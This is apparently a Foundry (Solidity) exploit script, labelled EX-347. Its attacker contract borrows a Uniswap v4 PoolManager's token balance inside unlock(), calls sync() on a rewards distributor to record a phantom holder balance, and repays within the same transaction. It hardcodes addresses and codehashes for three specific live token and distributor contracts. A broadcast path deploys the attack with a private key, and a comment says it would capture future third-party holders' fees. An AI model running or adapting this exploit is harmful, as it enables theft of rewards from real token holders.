// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {Script, console2} from "forge-std/Script.sol";

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}
interface IPoolManagerX {
    function unlock(bytes calldata) external returns (bytes memory);
    function take(address, address, uint256) external;
    function sync(address) external;
    function settle() external returns (uint256);
}
interface IDistributorX {
    function token() external view returns (address);
    function weth() external view returns (address);
    function poolManager() external view returns (address);
    function sync() external;
    function registeredBalance(address) external view returns (uint256);
    function totalRegisteredSupply() external view returns (uint256);
    function lastAccountedBalance() external view returns (uint256);
}

/// @notice Attacker contract for EX-347: borrows the Uniswap v4 PoolManager's entire
/// token balance inside unlock() (free transient accounting borrow), calls old
/// LaunchpadRewardsDistributor.sync() while holding it, then repays the exact balance
/// in the same transaction. Permanently records a phantom registeredBalance with 0 tokens.
contract PhantomSnapshot {
    IPoolManagerX public constant PM = IPoolManagerX(0x8366a39CC670B4001A1121B8F6A443A643e40951);
    receive() external payable {}

    function attack(address token, address dist) external returns (uint256 registered) {
        uint256 amount = IERC20X(token).balanceOf(address(PM));
        require(amount > 0, "PoolManager token balance is zero");
        PM.unlock(abi.encode(token, dist, amount));
        registered = IDistributorX(dist).registeredBalance(address(this));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == address(PM), "not pool manager");
        (address token, address dist, uint256 amount) = abi.decode(data, (address, address, uint256));
        PM.take(token, address(this), amount);
        // Old LaunchpadRewardsDistributor snapshots balanceOf(msg.sender) with no transfer proof.
        IDistributorX(dist).sync();
        // Repay exact token balance; transient v4 delta cleared.
        PM.sync(token);
        require(IERC20X(token).transfer(address(PM), amount), "repay failed");
        PM.settle();
        return abi.encode(amount);
    }
}

/// @notice EX-347 NO-GO guarded script. Default dry-run uses dummy key 1 and sends nothing.
/// Broadcast requires BOTH CONFIRM_BROADCAST=YES and ALLOW_NOGO_EX347=YES (NO-GO: expected
/// net now = $0; bug only captures future third-party holder fees).
contract EtherSharePhantom is Script {
    address constant PM = 0x8366a39CC670B4001A1121B8F6A443A643e40951;
    address constant WETH = 0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73;

    address constant CARDIP = 0x0D2CbEF988Cee1BD5EE6D3e87A04651467181136;
    address constant CARDIP_DIST = 0x185598B2983772B0F5e677903657AD2efa2D525a;
    address constant GTI = 0xd3675170B3C1517c97c6Cea21d82bFf524181d9a;
    address constant GTI_DIST = 0x7aa29c73b44ef3D3f794a9EcD3fe726f2A603468;
    address constant GRINCH = 0x2e5eEf1B1Cb78CC2c29A1b92586719b5AD00D7E4;
    address constant GRINCH_DIST = 0x3DdBC1E07875Bf831a2e087963b8E48cA979eC92;

    bytes32 constant H_CARDIP = 0xb6b25855df16a383928d8ffb4c615ad81e05cf472f01d9bb43a4c62aa73888d6;
    bytes32 constant H_GTI = 0xc5e310b5f12662edfa65c70f6b987c2789baa0631c5a80202901c980f33a9dc3;
    bytes32 constant H_GRINCH = 0x844ceb9af3058a6ff9ac14bf9d8004ae3bf01c3ed256d99bdd139a799623e8ba;

    function _checkTarget(address token, address dist) internal view {
        require(token.code.length > 0 && dist.code.length > 0, "missing code");
        IDistributorX d = IDistributorX(dist);
        require(d.token() == token, "token mismatch");
        require(d.weth() == WETH, "weth mismatch");
        require(d.poolManager() == PM, "poolManager mismatch");
        if (dist == CARDIP_DIST) require(dist.codehash == H_CARDIP, "CARDIP dist codehash changed");
        else if (dist == GTI_DIST) require(dist.codehash == H_GTI, "GTI dist codehash changed");
        else if (dist == GRINCH_DIST) require(dist.codehash == H_GRINCH, "GRINCH dist codehash changed");
        else revert("unknown target");
    }

    function _report(string memory label, address token, address dist, bool doAttack) internal {
        _checkTarget(token, dist);
        IDistributorX d = IDistributorX(dist);
        uint256 pmBal = IERC20X(token).balanceOf(PM);
        uint256 totBefore = d.totalRegisteredSupply();
        uint256 tokBal = IERC20X(token).balanceOf(dist);
        uint256 ethBal = dist.balance;
        uint256 acc = d.lastAccountedBalance();
        console2.log("--- target", label);
        console2.log("  pmTokenBalance", pmBal);
        console2.log("  totalRegisteredBefore", totBefore);
        console2.log("  distTokenBalance", tokBal);
        console2.log("  distEthBalance", ethBal);
        console2.log("  lastAccountedBalance", acc);
        console2.log("  unaccountedEthDelta", ethBal > acc ? ethBal - acc : 0);
        if (doAttack) {
            PhantomSnapshot a = new PhantomSnapshot();
            uint256 reg = a.attack(token, dist);
            uint256 afterTot = d.totalRegisteredSupply();
            console2.log("  attackerRegistered", reg);
            console2.log("  totalRegisteredAfter", afterTot);
            console2.log("  attackerShareBps", afterTot > 0 ? reg * 10000 / afterTot : 0);
            console2.log("  attackerTokenBalanceAfter", IERC20X(token).balanceOf(address(a)));
            console2.log("  expectedNetNowUsd", uint256(0));
        }
    }

    function run() external {
        require(block.chainid == 4663, "wrong chain: Robinhood Chain 4663 required");
        require(WETH.code.length > 0 && PM.code.length > 0, "WETH/PoolManager missing");
        bool confirmed = keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("")))) == keccak256(bytes("YES"))
            && keccak256(bytes(vm.envOr("ALLOW_NOGO_EX347", string("")))) == keccak256(bytes("YES"));
        uint256 pk = 1;
        if (confirmed) {
            pk = vm.envUint("PRIVATE_KEY");
        } else {
            vm.deal(vm.addr(pk), 1 ether);
        }
        console2.log("chainid", block.chainid);
        console2.log("block.timestamp", block.timestamp);
        console2.log("confirmed broadcast", confirmed ? 1 : 0);
        console2.log("NO-GO NOTE: live unharvested fee delta = 0; expected net now = $0; only future third-party fees are captured.");

        if (!confirmed) {
            _report("CARDIP", CARDIP, CARDIP_DIST, true);
            _report("GTI", GTI, GTI_DIST, true);
            _report("GRINCH", GRINCH, GRINCH_DIST, true);
            console2.log("DRY-RUN COMPLETE: local simulation only, no transaction sent.");
            console2.log("Broadcast requires CONFIRM_BROADCAST=YES ALLOW_NOGO_EX347=YES PRIVATE_KEY=... and --broadcast");
            return;
        }

        // Confirmed broadcast path (NO-GO; only for reproducibility/audit).
        vm.startBroadcast(pk);
        PhantomSnapshot attacker = new PhantomSnapshot();
        attacker.attack(CARDIP, CARDIP_DIST);
        attacker.attack(GTI, GTI_DIST);
        attacker.attack(GRINCH, GRINCH_DIST);
        vm.stopBroadcast();
        console2.log("BROADCAST SENT attacker", address(attacker));
    }
}
